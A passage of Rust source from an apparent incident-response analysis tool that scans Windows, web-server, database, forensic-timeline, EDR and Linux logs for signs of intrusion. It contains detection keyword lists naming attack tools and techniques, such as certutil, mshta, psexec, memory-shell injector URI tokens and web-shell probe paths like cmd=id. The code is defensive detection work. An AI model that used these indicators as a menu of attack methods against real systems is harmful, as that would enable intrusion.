           AND COALESCE(NULLIF(time,0),?3) BETWEEN ?1 AND ?2
         ORDER BY COALESCE(NULLIF(time,0),?3) ASC,rowid ASC LIMIT 20001";
    if let Ok(mut stmt) = conn.prepare(row_sql) {
        let mut rows = stmt
            .query_map([t0, t1, snapshot_anchor], |r| {
                Ok((r.get::<_, i64>(0)?, r.get::<_, Option<i64>>(1)?, r.get::<_, Option<String>>(2)?,
                    r.get::<_, Option<String>>(3)?, r.get::<_, Option<String>>(4)?, r.get::<_, Option<String>>(5)?,
                    r.get::<_,Option<String>>(6)?, r.get::<_, i64>(7)?))
            })
            .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
            .unwrap_or_default();
        if rows.len() > 20000 {
            rows.truncate(20000);
            trunc.push("windows");
        }
        for (time, eid, ip, user, summary, provider, data, id) in rows {
            let mk_ev = |time: i64, rule: &str, rule_title: &str, sev: &'static str, kc: &'static str,
                         actor: String, text: String, origin: String| Ev {
                time, module: "windows", batch: batch.into(), batch_name: batch_name.into(),
                severity: sev, rule: rule.into(), rule_title: rule_title.into(), kill_chain: kc,
                actor, text, origin, row_id: Some(id),
            };
            let text = summary.clone().unwrap_or_default();
            let origin = provider.clone().unwrap_or_default();
            let actor = ip.clone().filter(|s| !s.is_empty()).or(user).unwrap_or_default();
            let hits = detect_rules::tag_windows(eid, &text);
            if matches!(eid, Some(7045) | Some(4688)) && !hits.is_empty() {
                if let Some(ip) = ip.filter(|s| s.parse::<std::net::IpAddr>().is_ok()) {
                    s.host_exec_ips.insert(ip);
                }
                if eid == Some(4688) {
                    if let Some(session) = data.as_deref().and_then(|s|serde_json::from_str::<serde_json::Value>(s).ok())
                        .and_then(|v|v["SubjectLogonId"].as_str().map(str::to_ascii_lowercase)) {
                        if let Some((_,ip)) = logon_ips.get(&session).and_then(|rows|rows.iter().rev().find(|(t,_)|*t <= time)) {
                            s.host_exec_ips.insert(ip.clone());
                        }
                    }
                }
            }
            let is_mssql_danger = provider.as_deref().map(|p| p.contains("MSSQL")).unwrap_or(false)
                && text.contains("⚠");
            if eid == Some(7045) {
                s.svc7045.push(Ev { time, module: "windows", batch: batch.into(), batch_name: batch_name.into(),
                    severity: "", rule: String::new(), rule_title: String::new(), kill_chain: "", actor: actor.clone(), text: text.clone(),
                    origin: String::new(), row_id: Some(id) });
            }
            if eid == Some(4688) && !text.is_empty() {
                let susp = text.contains("cmd") || text.contains("powershell") || text.contains("certutil")
                    || text.contains("wscript") || text.contains("mshta") || text.contains("psexec");
                // EVD-09：不再对命令行全文做工具白名单匹配（攻击者执行 psexec/procexp 不应被抑制），
                // 仅按 Provider 抑制采集工具自身产物
                if susp && !whitelisted(&origin) {
                    s.proc4688_susp.push(Ev { time, module: "windows", batch: batch.into(), batch_name: batch_name.into(),
                        severity: "", rule: "exec".into(), rule_title: "主机侧命令执行".into(), kill_chain: "execution", actor: actor.clone(), text: text.clone(),
                        origin: String::new(), row_id: Some(id) });
                }
            }
            if eid == Some(1102) {
                push_ev(filtered, evidence, mk_ev(time, "w-audit-clear", "审计日志清除", "严重", "defense-evasion", actor.clone(), text.clone(), origin.clone()));
            }
            // 浏览器下载事件中的可执行/脚本附件（银狐类钓鱼投递入口）
            if provider.as_deref().map(|p| p.eq_ignore_ascii_case("Download")).unwrap_or(false) && s.download_susp.len() < 50 {
                let lower = text.to_lowercase();
                let is_exec = [".exe", ".scr", ".msi", ".bat", ".vbs", ".hta", ".zip", ".7z", ".jar"].iter().any(|e| lower.contains(e));
                if is_exec && !whitelisted(&origin) {
                    let ev = mk_ev(time, "dl-susp", "可疑下载（可执行附件）", "中危", "initial-access", actor.clone(), text.clone(), origin.clone());
                    s.download_susp.push(ev.clone());
                    push_ev(filtered, evidence, ev);
                }
            }
            if (eid == Some(1149) || eid == Some(1024) || eid == Some(1025) || eid == Some(21) || eid == Some(24) || eid == Some(40))
                && s.terminal_rdp.len() < 50
            {
                push_ev(filtered, evidence, mk_ev(time, "rdp-aux", "RDP 连接事件", "中危", "initial-access", actor.clone(), text.clone(), origin.clone()));
                s.terminal_rdp.push(Ev { time, module: "windows", batch: batch.into(), batch_name: batch_name.into(),
                    severity: "", rule: String::new(), rule_title: String::new(), kill_chain: "", actor: actor.clone(), text: text.clone(),
                    origin: String::new(), row_id: Some(id) });
            }
            for r in hits {
                if tags.len() < TAG_STREAM_CAP {
                    tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: text.clone() });
                }
                if r.attack_type == "T5" && s.ransom_rule_hits.len() < 50 {
                    s.ransom_rule_hits.push(mk_ev(time, r.id, r.title, r.severity.label(), r.kill_chain, actor.clone(), text.clone(), origin.clone()));
                }
                if r.id == "w-rat-tool" && s.rat_hits.len() < 50 {
                    s.rat_hits.push(mk_ev(time, r.id, r.title, r.severity.label(), r.kill_chain, actor.clone(), text.clone(), origin.clone()));
                }
                if r.attack_type == "T3" || r.severity >= detect_rules::Sev::High {
                    let ev = mk_ev(time, r.id, r.title, r.severity.label(), r.kill_chain, actor.clone(), text.clone(), origin.clone());
                    if is_mssql_danger && r.severity >= detect_rules::Sev::High {
                        s.mssql_danger.push(ev.clone());
                    }
                    push_ev(filtered, evidence, ev);
                }
            }
        }
    }
}

fn gather_middleware(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    s: &mut MwSignals,
    evidence: &mut Vec<Ev>,
    tags: &mut Vec<TagHit>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    // 三段扫描：①预筛（状态码>=400 或 POST/PUT，攻击行绝大多数在此）；
    // ②若①无任何规则命中，全窗口小上限补扫；
    // ③利用成功补扫——预筛看不到「2xx GET」的探测成功行（如 cmd=id 返回 200），
    //   用①命中的攻击行 URI 特征（路径/参数名 token）LIKE 定向捞回，正则仍逐行把关。
    // 旧批次无 XFF 列时自动降级（归因回退源 IP）。
    let has_xff = conn
        .query_row("SELECT 1 FROM pragma_table_info('MiddlewareAccessLog') WHERE name='XFF'", [], |_| Ok(1))
        .unwrap_or(0) == 1;
    let cols = if has_xff { ", 状态码, XFF" } else { ", 状态码" };
    // EVD-08：主扫段 LIMIT+1 探测触顶（噪声灌满窗口时后段攻击行会被切掉，触顶显式上报）
    let prefilter_sql = format!("SELECT id, 时间, 源IP, 方法, URI, UserAgent{cols} FROM MiddlewareAccessLog
         WHERE 时间 BETWEEN ?1 AND ?2 AND (状态码 >= 400 OR 方法 IN ('POST','PUT')) ORDER BY 时间 ASC LIMIT 15001");
    let full_sql = format!("SELECT id, 时间, 源IP, 方法, URI, UserAgent{cols} FROM MiddlewareAccessLog
         WHERE 时间 BETWEEN ?1 AND ?2 ORDER BY 时间 ASC LIMIT 3001");

    s.success_first = i64::MAX;
    let mut rule_counts: BTreeMap<String, (String, u64)> = BTreeMap::new(); // rule_id → (title, count)
    let mut examples: BTreeMap<(String, String), u8> = BTreeMap::new(); // (rule, actor) → 已入证据条数
    // 攻击行 URI 特征 token（分桶收集，防一类挤占另一类）：参数名（cmd= 等，成功复现关键）
    // 与路径（/eval-stdin.php 等，量大易饱和）；供 ③ 段 LIKE 定向捞回 2xx 行
    let mut tok_params: Vec<String> = Vec::new();
    let mut tok_paths: Vec<String> = Vec::new();
    let mut seen: std::collections::HashSet<i64> = std::collections::HashSet::new(); // 跨段行去重
    let n1 = scan_mw_rows(conn, &prefilter_sql, &[&t0, &t1], has_xff, batch, batch_name, s, evidence, tags, &mut rule_counts, &mut examples, &mut tok_params, &mut tok_paths, &mut seen, filtered);
    if n1 > 15000 {
        trunc.push("middleware");
    }
    s.scan_rows = n1.min(15000) as u64;
    if rule_counts.is_empty() {
        s.scan_rows = scan_mw_rows(conn, &full_sql, &[&t0, &t1], has_xff, batch, batch_name, s, evidence, tags, &mut rule_counts, &mut examples, &mut tok_params, &mut tok_paths, &mut seen, filtered) as u64;
    }
    if !rule_counts.is_empty() {
        // 参数名 token 优先（选择性高、直接对应命令执行复现），路径补位
        for v in [&mut tok_params, &mut tok_paths] {
            v.sort();
            v.dedup();
        }
        let mut tokens = std::mem::take(&mut tok_params);
        tokens.append(&mut tok_paths);
        tokens.truncate(8);
        if !tokens.is_empty() {
            let conds: Vec<String> = (0..tokens.len()).map(|i| format!("CAST(URI AS TEXT) LIKE ?{}", i + 3)).collect();
            let sql = format!("SELECT id, 时间, 源IP, 方法, URI, UserAgent{cols} FROM MiddlewareAccessLog
                 WHERE 时间 BETWEEN ?1 AND ?2 AND 方法='GET' AND 状态码 BETWEEN 200 AND 399 AND ({})
                 ORDER BY 时间 ASC LIMIT 3000", conds.join(" OR "));
            let pats: Vec<String> = tokens.iter().map(|t| format!("%{t}%")).collect();
            let mut params: Vec<&dyn rusqlite::ToSql> = vec![&t0, &t1];
            for p in &pats {
                params.push(p);
            }
            scan_mw_rows(conn, &sql, &params, has_xff, batch, batch_name, s, evidence, tags, &mut rule_counts, &mut examples, &mut Vec::new(), &mut Vec::new(), &mut seen, filtered);
        }
    }
    // ④ D4：内存马注入器 URI 补扫——注入器访问常为 GET 2xx（注册成功），预筛与 token 段均不可见；
    //    与 m-memshell-inject-uri 规则词表对齐（LIKE 粗捞，正则逐行把关）
    {
        let injector_toks = ["%inject%", "%memshell%", "%memoryshell%", "%regfilter%", "%addservlet%", "%injectfilter%", "%loadclass%"];
        let conds: Vec<String> = (0..injector_toks.len()).map(|i| format!("CAST(URI AS TEXT) LIKE ?{}", i + 3)).collect();
        let sql = format!("SELECT id, 时间, 源IP, 方法, URI, UserAgent{cols} FROM MiddlewareAccessLog
             WHERE 时间 BETWEEN ?1 AND ?2 AND 状态码 BETWEEN 200 AND 399 AND ({})
             ORDER BY 时间 ASC LIMIT 3000", conds.join(" OR "));
        let mut params: Vec<&dyn rusqlite::ToSql> = vec![&t0, &t1];
        for p in &injector_toks {
            params.push(p);
        }
        scan_mw_rows(conn, &sql, &params, has_xff, batch, batch_name, s, evidence, tags, &mut rule_counts, &mut examples, &mut Vec::new(), &mut Vec::new(), &mut seen, filtered);
    }
    let mut hits: Vec<(String, u64)> = rule_counts.into_iter().map(|(_, (t, c))| (t, c)).collect();
    hits.sort_by(|a, b| b.1.cmp(&a.1));
    s.rule_hits = hits;
}

/// 扫一段中间件行：打标 → 计数 + 每（规则×主体）保留 ≤2 条证据样例；
/// 主体归因优先取 XFF 链首个外网 IP（前置代理场景源 IP 全是代理段）；2xx 命中行计利用成功信号。
fn scan_mw_rows(
    conn: &WinConn,
    sql: &str,
    params: &[&dyn rusqlite::ToSql],
    has_xff: bool,
    batch: &str,
    batch_name: &str,
    s: &mut MwSignals,
    evidence: &mut Vec<Ev>,
    tags: &mut Vec<TagHit>,
    rule_counts: &mut BTreeMap<String, (String, u64)>,
    examples: &mut BTreeMap<(String, String), u8>,
    tok_params: &mut Vec<String>,
    tok_paths: &mut Vec<String>,
    seen: &mut std::collections::HashSet<i64>,
    filtered: &mut u64,
) -> usize {
    let Ok(mut stmt) = conn.prepare(sql) else {
        return 0;
    };
    let rows = stmt
        .query_map(params, |r| {
            let uri = r.get::<_, Option<Vec<u8>>>(4).ok().flatten().unwrap_or_default();
            let ua = r.get::<_, Option<Vec<u8>>>(5).ok().flatten().unwrap_or_default();
            let xff = if has_xff {
                r.get::<_, Option<Vec<u8>>>(7).ok().flatten().map(|b| String::from_utf8_lossy(&b).into_owned())
            } else {
                None
            };
            Ok((
                r.get::<_, i64>(0)?,
                r.get::<_, i64>(1)?,
                r.get::<_, Option<String>>(2).ok().flatten().unwrap_or_default(),
                r.get::<_, Option<String>>(3).ok().flatten().unwrap_or_default(),
                String::from_utf8_lossy(&uri).into_owned(),
                String::from_utf8_lossy(&ua).into_owned(),
                r.get::<_, Option<i64>>(6).ok().flatten(),
                xff,
            ))
        })
        .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
        .unwrap_or_default();
    let n = rows.len();
    for (id, time, ip, method, uri, ua, status, xff) in rows {
        if !seen.insert(id) {
            continue;
        }
        let text = format!("{method} {uri} {ua}");
        let actor = pick_actor(xff.as_deref(), &ip);
        let matched = detect_rules::tag_middleware(&text);
        if matched.is_empty() {
            continue;
        }
        // URI 特征 token（分桶，供利用成功补扫段 LIKE 捞回 2xx 行）：
        // 参数名桶恒收 ≤8（成功复现关键、量少）；路径桶 ≤8（eval-stdin 类探测量大易饱和）
        if let Some(q) = uri.split_once('?').map(|(_, q)| q) {
            for kv in q.split('&').take(8) {
                if let Some(name) = kv.split('=').next().filter(|n| n.len() >= 3) {
                    let t = format!("{name}=");
                    if tok_params.len() < 8 && !tok_params.contains(&t) {
                        tok_params.push(t);
                    }
                }
            }
        }
        if tok_paths.len() < 8 {
            if let Some(path) = uri.split('?').next().filter(|p| p.len() >= 4) {
                let t = path.to_string();
                if !tok_paths.contains(&t) {
                    tok_paths.push(t);
                }
            }
        }
        // 攻击特征请求返回 2xx → 利用可能成功（区别于被 4xx 拒绝的纯探测）
        if matches!(status, Some(st) if (200..300).contains(&st)) {
            s.success_hits += 1;
            s.success_first = s.success_first.min(time);
            if matched.iter().any(|r| r.severity >= detect_rules::Sev::High) {
                s.success_critical = true;
            }
            if s.success_examples.len() < 2 {
                s.success_examples.push(format!("{actor} {text} [{status:?}]"));
            }
        }
        for r in matched {
            if tags.len() < TAG_STREAM_CAP {
                tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: text.clone() });
            }
            *s.attack_by_ip.entry(actor.clone()).or_insert(0) += 1;
            rule_counts
                .entry(r.id.to_string())
                .and_modify(|(_, c)| *c += 1)
                .or_insert_with(|| (r.title.to_string(), 1));
            if r.id == "m-file-upload" {
                s.upload_hits += 1;
            }
            if r.id == "m-webshell-path" && s.webshell_hits.len() < 20 {
                s.webshell_hits.push(Ev { time, module: "middleware", batch: batch.into(), batch_name: batch_name.into(),
                    severity: r.severity.label(), rule: r.id.into(), rule_title: r.title.into(),
                    kill_chain: r.kill_chain, actor: actor.clone(), text: text.clone(), origin: String::new(), row_id: Some(id) });
            }
            // 证据样例：每（规则×主体）保留 ≤2 条，兼顾明细可读与降噪
            let key = (r.id.to_string(), actor.clone());
            let taken = examples.entry(key).or_insert(0);
            if *taken < 2 {
                *taken += 1;
                push_ev(filtered, evidence, Ev { time, module: "middleware", batch: batch.into(), batch_name: batch_name.into(),
                    severity: r.severity.label(), rule: r.id.into(), rule_title: r.title.into(),
                    kill_chain: r.kill_chain, actor: actor.clone(), text: text.clone(), origin: String::new(), row_id: Some(id) });
            }
        }
    }
    n
}

/// D2：数据库批次证据抓取——mysql_general/mysql_error/postgresql/redis 事件按窗口过滤后
/// 走 tag_database 打标（全 d-* 族规则），命中入证据/画像/T4 跨源信号；
/// AOF（time=0）等无时间线索事件天然落在窗口外（时间锚定语义）。
/// 证据样例每（规则×主体）≤2 条（与中间件同口径）。
fn gather_database(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    s: &mut DbSignals,
    evidence: &mut Vec<Ev>,
    tags: &mut Vec<TagHit>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    let Ok(mut stmt) = conn.prepare(
        // EVD-08：LIMIT 20001 探测触顶（ORDER BY time 下窗口后段的攻击行可能被切掉）
        "SELECT time, IFNULL(ip,''), IFNULL(user,''), source, IFNULL(kind,''), IFNULL(summary,''), content, rowid
         FROM database_event WHERE time BETWEEN ?1 AND ?2 ORDER BY time ASC,rowid ASC LIMIT 20001",
    ) else {
        return;
    };
    let mut rows = stmt
        .query_map([t0, t1], |r| {
            Ok((
                r.get::<_, i64>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
                r.get::<_, String>(3)?,
                r.get::<_, String>(4)?,
                r.get::<_, Option<String>>(5)?.unwrap_or_default(),
                r.get::<_, Option<String>>(6)?.unwrap_or_default(), r.get::<_, i64>(7)?,
            ))
        })
        .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
        .unwrap_or_default();
    drop(stmt);
    if rows.len() > 20000 {
        rows.truncate(20000);
        trunc.push("database");
    }
    let mut rule_counts: BTreeMap<String, (String, u64)> = BTreeMap::new();
    let mut examples: BTreeMap<(String, String), u8> = BTreeMap::new();
    for (time, ip, user, source, kind, summary, content, id) in rows {
        // 认证失败（弱口令爆破）按 IP 聚合（含未被规则覆盖的来源兜底）
        if kind == "auth_failed" {
            let f = s.fail_by_ip.entry(ip.clone()).or_default();
            if f.count == 0 {
                f.first = time;
            }
            f.count += 1;
            f.last = f.last.max(time);
        }
        let text = format!("{source} {kind} {user} {summary} {content}");
        let matched = detect_rules::tag_database(&text);
        if matched.is_empty() {
            continue;
        }
        let actor = ip;
        for r in matched {
            if tags.len() < TAG_STREAM_CAP {
                tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: text.clone() });
            }
            *s.attack_by_ip.entry(actor.clone()).or_insert(0) += 1;
            rule_counts
                .entry(r.id.to_string())
                .and_modify(|(_, c)| *c += 1)
                .or_insert_with(|| (r.title.to_string(), 1));
            if r.id == "d-sqli-statement" && s.sqli_hits.len() < 20 {
                s.sqli_hits.push(Ev {
                    time, module: "database", batch: batch.into(), batch_name: batch_name.into(),
                    severity: r.severity.label(), rule: r.id.into(), rule_title: r.title.into(),
                    kill_chain: r.kill_chain, actor: actor.clone(),
                    text: truncate(&content, 160),
                    origin: String::new(), row_id: Some(id),
                });
            }
            let key = (r.id.to_string(), actor.clone());
            let taken = examples.entry(key).or_insert(0);
            if *taken < 2 {
                *taken += 1;
                push_ev(filtered, evidence, Ev {
                    time, module: "database", batch: batch.into(), batch_name: batch_name.into(),
                    severity: r.severity.label(), rule: r.id.into(), rule_title: r.title.into(),
                    kill_chain: r.kill_chain, actor: actor.clone(), text: truncate(&text, 200),
                    origin: source.clone(), row_id: Some(id),
                });
            }
        }
    }
    let mut hits: Vec<(String, u64)> = rule_counts.into_iter().map(|(_, (t, c))| (t, c)).collect();
    hits.sort_by(|a, b| b.1.cmp(&a.1));
    s.rule_hits = hits;
}

/// Q6：主机取证批次证据抓取——plaso 时间线窗口过滤后走 tag_forensics 打标
/// （f-ransom-file 入 T5 勒索落地证据；f-exec/f-persist 入执行/持久化痕迹），
/// 证据样例每（规则×主机）≤2 条；无时间线索事件（time=0）天然窗口外。
#[allow(clippy::too_many_arguments)] // EVD-08/09 增补 filtered/trunc 透传（与兄弟 gather 同口径）
fn gather_forensics(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    s: &mut FsSignals,
    evidence: &mut Vec<Ev>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    let Ok(mut stmt) = conn.prepare(
        // EVD-08：LIMIT 20001 探测触顶
        "SELECT time, IFNULL(desc_kind,''), IFNULL(parser,''), message, IFNULL(hostname,''), IFNULL(username,'')
         FROM forensics_event WHERE time BETWEEN ?1 AND ?2 ORDER BY time ASC LIMIT 20001",
    ) else {
        return;
    };
    let mut rows = stmt
        .query_map([t0, t1], |r| {
            Ok((
                r.get::<_, i64>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
                r.get::<_, Option<String>>(3)?.unwrap_or_default(),
                r.get::<_, String>(4)?,
                r.get::<_, String>(5)?,
            ))
        })
        .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
        .unwrap_or_default();
    drop(stmt);
    if rows.len() > 20000 {
        rows.truncate(20000);
        trunc.push("forensics");
    }
    let mut rule_counts: BTreeMap<String, (String, u64)> = BTreeMap::new();
    let mut examples: BTreeMap<(String, String), u8> = BTreeMap::new();
    for (time, desc, parser, message, hostname, username) in rows {
        let text = format!("{desc} {parser} {hostname} {message}");
        let matched = detect_rules::tag_forensics(&text);
        if matched.is_empty() {
            continue;
        }
        let actor = if hostname.is_empty() { username } else { hostname };
        for r in matched {
            rule_counts
                .entry(r.id.to_string())
                .and_modify(|(_, c)| *c += 1)
                .or_insert_with(|| (r.title.to_string(), 1));
            let ev = Ev {
                time, module: "forensics", batch: batch.into(), batch_name: batch_name.into(),
                severity: r.severity.label(), rule: r.id.into(), rule_title: r.title.into(),
                kill_chain: r.kill_chain, actor: actor.clone(),
                text: format!("[{desc}|{parser}] {}", truncate(&message, 160)),
                origin: parser.clone(), row_id: None,
            };
            if r.id == "f-ransom-file" && s.ransom_hits.len() < 20 {
                s.ransom_hits.push(ev.clone());
            } else if s.exec_persist_hits.len() < 20 {
                s.exec_persist_hits.push(ev.clone());
            }
            let key = (r.id.to_string(), actor.clone());
            let taken = examples.entry(key).or_insert(0);
            if *taken < 2 {
                *taken += 1;
                push_ev(filtered, evidence, ev);
            }
        }
    }
    let mut hits: Vec<(String, u64)> = rule_counts.into_iter().map(|(_, (t, c))| (t, c)).collect();
    hits.sort_by(|a, b| b.1.cmp(&a.1));
    s.rule_hits = hits;
}

/// E6：EDR 批次——外网外联抓取（c_time 毫秒窗口换算）。
/// 用户可写目录进程的外网外联为高严重度证据（伪装落地马 C2 心跳）；其余外联按 (dst,进程)
/// 每对 ≤2 条样例入证据（画像聚合可见），洪水量截断保护与 forensics 同口径。
#[allow(clippy::too_many_arguments)] // 与 gather_forensics/gather_linux 同构签名
fn gather_edr(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    scoped_time: bool,
    s: &mut EdrSignals,
    evidence: &mut Vec<Ev>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    let normalized = "CASE WHEN length(trim(n.c_time)) BETWEEN 1 AND 18 AND trim(n.c_time) NOT GLOB '*[^0-9]*'
                      THEN CASE WHEN CAST(n.c_time AS INTEGER)>=100000000000 THEN CAST(n.c_time AS INTEGER)/1000
                           ELSE CAST(n.c_time AS INTEGER) END ELSE 0 END";
    let (timestamp, predicate, order) = if scoped_time {
        (normalized, "event_time > 0 AND event_time BETWEEN ?1 AND ?2", "event_time")
    } else {
        ("CAST(n.c_time AS INTEGER)/1000", "CAST(n.c_time AS INTEGER) BETWEEN ?1 * 1000 AND ?2 * 1000", "n.c_time")
    };
    let has_column = |table: &str, column: &str| conn.query_row(
        "SELECT count(*)>0 FROM pragma_table_info(?1) WHERE name=?2 COLLATE NOCASE",
        [table, column], |row| row.get::<_, bool>(0)
    ).unwrap_or(false);
    let with_paths = !scoped_time || (has_column("net_connect_operator", "src_hash")
        && has_column("processes", "hash") && has_column("processes", "p_path_hash")
        && has_column("files", "hash") && has_column("files", "file"));
    let path = if with_paths && scoped_time {
        "IFNULL((SELECT f.file FROM processes p LEFT JOIN files f ON f.hash=p.p_path_hash
          WHERE p.hash=n.src_hash ORDER BY p.rowid,f.rowid LIMIT 1),'')"
    } else if with_paths { "IFNULL(f.file,'')" } else { "''" };
    let joins = if with_paths && !scoped_time {
        "LEFT JOIN processes p ON p.hash = n.src_hash LEFT JOIN files f ON f.hash = p.p_path_hash"
    } else { "" };
    let sql = format!("SELECT {timestamp} AS event_time, IFNULL(n.dst_ip,''), IFNULL(n.dst_port,''), {path}, n.rowid
                      FROM net_connect_operator n {joins}
                      WHERE {predicate} ORDER BY {order} ASC,n.rowid ASC LIMIT 20001");
    let Ok(mut stmt) = conn.prepare(&sql) else {
        return;
    };
    let rows: Vec<(i64, String, String, String, i64)> = stmt
        .query_map([t0, t1], |r| {
            Ok((
                r.get::<_, i64>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
                r.get::<_, String>(3)?, r.get::<_, i64>(4)?,
            ))
        })
        .map(|it| it.filter_map(Result::ok).collect::<Vec<_>>())
        .unwrap_or_default();
    drop(stmt);
    let hit = rows.len() > 20000;
    if hit {
        trunc.push("edr");
    }
    let mut taken: BTreeMap<(String, String), u8> = BTreeMap::new();
    for (time, dst, port, path, id) in rows.into_iter().take(20000) {
        if !is_external_ip(&dst) {
            continue;
        }
        let user_dir = user_writable_path(&path.to_ascii_lowercase());
        let ev = Ev {
            time, module: "edr", batch: batch.into(), batch_name: batch_name.into(),
            severity: if user_dir { "high" } else { "low" },
            rule: if user_dir { "edr-appdata-outbound" } else { "edr-external" }.into(),
            rule_title: if user_dir { "用户目录进程外网外联" } else { "进程外网外联" }.into(),
            kill_chain: "command-and-control",
            actor: dst.clone(),
            text: format!("外联 {dst}:{port}（进程 {}）", if path.is_empty() { "-" } else { &path }),
            origin: "net_connect_operator".into(), row_id: Some(id),
        };
        if user_dir {
            if s.suspicious.len() < 50 {
                s.suspicious.push(ev.clone());
            }
            push_ev(filtered, evidence, ev);
        } else {
            let key = (dst, path);
            let n = taken.entry(key).or_insert(0);
            if *n < 2 {
                *n += 1;
                push_ev(filtered, evidence, ev);
            }
        }
    }
}

/// E6：EDR 用户目录外联 → T4 条目加分（低→中、score+1、理由追加）；无 T4 时不另立条目
fn boost_t4_with_edr(types: &mut Vec<serde_json::Value>, s: &EdrSignals) {
    if s.suspicious.is_empty() {
        return;
    }
    if let Some(t4) = types.iter_mut().find(|t| t["id"].as_str() == Some("T4")) {
        t4["score"] = json!(t4["score"].as_u64().unwrap_or(0) + 1);
        if t4["confidence"].as_str() == Some("低") {
            t4["confidence"] = json!("中");
        }
        let top = &s.suspicious[0];
        if let Some(rs) = t4["reasons"].as_array_mut() {
            rs.push(json!(format!(
                "EDR：用户目录进程外网外联 {} 次（如 {}）",
                s.suspicious.len(),
                top.text
            )));
        }
    }
}

/// 归因主体：X-Forwarded-For 链中首个外网 IP（真实客户端优先，前置代理场景源 IP 全是代理段）；无外网段回退源 IP
fn pick_actor(xff: Option<&str>, src_ip: &str) -> String {
    if let Some(chain) = xff {
        for part in chain.split(',') {
            let p = part.trim();
            if is_external_ip(p) {
                return p.to_string();
            }
        }
    }
    src_ip.to_string()
}

/// Linux 批次：SSH 爆破聚合 + 高价值来源行规则打标（L1~L4 / T5 勒索信）
fn gather_linux(
    conn: &WinConn,
    batch: &str,
    batch_name: &str,
    t0: i64,
    t1: i64,
    snapshot_anchor: i64,
    s: &mut LinuxSignals,
    evidence: &mut Vec<Ev>,
    tags: &mut Vec<TagHit>,
    filtered: &mut u64,
    trunc: &mut Vec<&'static str>,
) {
    // E7 证据覆盖探针
    if let Ok(mut stmt) = conn.prepare(
        "SELECT SUM(source='LinuxFilesinfo'), SUM(source='LnPersist'),
                SUM(source IN ('NetworkInfo','ListenPort','NetworkConnectionInfo') OR (source='HostInfo' AND kind='Listen'))
         FROM linux_event WHERE COALESCE(NULLIF(time,0),?3) BETWEEN ?1 AND ?2",
    ) {
        if let Ok((a, b, c)) = stmt.query_row([t0, t1, snapshot_anchor], |r| {
            Ok((r.get::<_, Option<i64>>(0)?, r.get::<_, Option<i64>>(1)?, r.get::<_, Option<i64>>(2)?))
        }) {
            s.n_web_files = a.unwrap_or(0) as u64;
            s.n_persist = b.unwrap_or(0) as u64;
            s.n_netstat = c.unwrap_or(0) as u64;
        }
    }

    // E1：登录类事件打标流（UserLoginInfo 行级；聚合统计之外保留 TagHit 供组合规则判定）
    if tags.len() < TAG_STREAM_CAP {
        if let Ok(mut stmt) = conn.prepare(
            "SELECT time, ip, user, content FROM linux_event
             WHERE source='UserLoginInfo' AND time BETWEEN ?1 AND ?2
             ORDER BY time ASC LIMIT ?3",
        ) {
            let rows: Vec<(i64, Option<String>, Option<String>, String)> = stmt
                .query_map(rusqlite::params![t0, t1, TAG_STREAM_CAP - tags.len()], |r| {
                    Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?))
                })
                .map(|it| it.filter_map(Result::ok).collect())
                .unwrap_or_default();
            for (time, ip, user, content) in rows {
                let actor = ip.filter(|s| !s.is_empty()).or(user).unwrap_or_default();
                for r in detect_rules::tag_linux("UserLoginInfo", &content) {
                    tags.push(TagHit { time, actor: actor.clone(), rule: r.id.to_string(), text: content.clone() });
                }
            }
        }
    }

    // SSH 失败/成功聚合（content 含 Failed/失败 与 Accepted/成功）
    if let Ok(mut stmt) = conn.prepare(
        "SELECT ip, COUNT(*), MIN(time), MAX(time) FROM linux_event
         WHERE source='UserLoginInfo' AND (content LIKE '%Failed%' OR content LIKE '%失败%')
           AND time BETWEEN ?1 AND ?2 AND ip IS NOT NULL AND ip != '' GROUP BY ip",
    ) {
        let rows: Vec<(String, u64, i64, i64)> = stmt
            .query_map([t0, t1], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for (ip, count, first, last) in rows {
            s.ssh_fail_by_ip.insert(ip, IpFail { count, first, last });
        }
    }
    // 登录成功（含 root 直接登录：L1 加分）
    if let Ok(mut stmt) = conn.prepare(
        "SELECT ip, MIN(time) FROM linux_event WHERE source='UserLoginInfo' AND (content LIKE '%Accepted%' OR content LIKE '%成功%') AND time BETWEEN ?1 AND ?2 AND ip != '' GROUP BY ip",
    ) {
        let rows: Vec<(String, i64)> = stmt
            .query_map([t0, t1], |r| Ok((r.get(0)?, r.get(1)?)))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for (ip, t) in rows {
            s.ssh_ok_by_ip.insert(ip, t);
        }
    }
    if let Ok(mut stmt) = conn.prepare(
        "SELECT ip, MIN(time) FROM linux_event WHERE source='UserLoginInfo' AND (content LIKE '%Accepted%' OR content LIKE '%成功%') AND user='root' AND time BETWEEN ?1 AND ?2 AND ip != '' GROUP BY ip",
    ) {
        let rows: Vec<String> = stmt
            .query_map([t0, t1], |r| r.get(0))
            .map(|it| it.filter_map(Result::ok).collect())
            .unwrap_or_default();
        for ip in rows {
            s.root_login_ips.insert(ip);
        }
    }

    // 高价值来源行打标 + RansomNote 登记
    let row_sql = "SELECT COALESCE(NULLIF(time,0),?3), source, kind, ip, user, IFNULL(path,''), IFNULL(content,''),
